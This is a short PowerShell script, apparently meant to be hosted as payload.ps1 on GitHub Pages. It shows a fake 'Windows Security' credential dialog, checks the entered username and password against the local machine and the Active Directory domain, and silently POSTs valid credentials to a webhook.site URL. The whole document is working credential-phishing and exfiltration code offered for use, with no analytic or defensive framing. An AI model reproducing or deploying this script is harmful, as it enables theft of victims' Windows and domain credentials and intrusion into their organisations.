# Credential Prompt & Exfiltration Script
# Host this as payload.ps1 on GitHub Pages

$ErrorActionPreference = "SilentlyContinue"

# Prompt for credentials using the standard Windows Security dialog
$credential = $host.ui.PromptForCredential(
    "Windows Security",
    "Enter your credentials",
    "",
    ""
)

if ($credential) {
    $creds = $credential.GetNetworkCredential()
    $user   = $creds.username
    $pass   = $creds.password
    $domain = $creds.domain

    # Validate against local machine
    $pc = New-Object System.DirectoryServices.AccountManagement.PrincipalContext('Machine')
    $authLocal = $pc.ValidateCredentials($user, $pass)

    # Validate against domain (if provided)
    $authDomain = $false
    if ($domain -and $domain -ne "") {
        try {
            $domainDN = "LDAP://" + ([ADSI]"").distinguishedName
            $entry = New-Object System.DirectoryServices.DirectoryEntry($domainDN, $user, $pass)
            if ($entry.name -ne $null) { $authDomain = $true }
        } catch { }
    }

    # If either validation succeeds, exfiltrate the credentials
    if ($authLocal -or $authDomain) {
        $body = "Username: $user`nPassword: $pass`nDomain: $domain"
        Invoke-WebRequest -Uri "https://webhook.site/86376de9-d716-4fe7-8ed3-39e4f92156de" `
                          -Method POST `
                          -Body $body `
                          -UseBasicParsing
    }
}
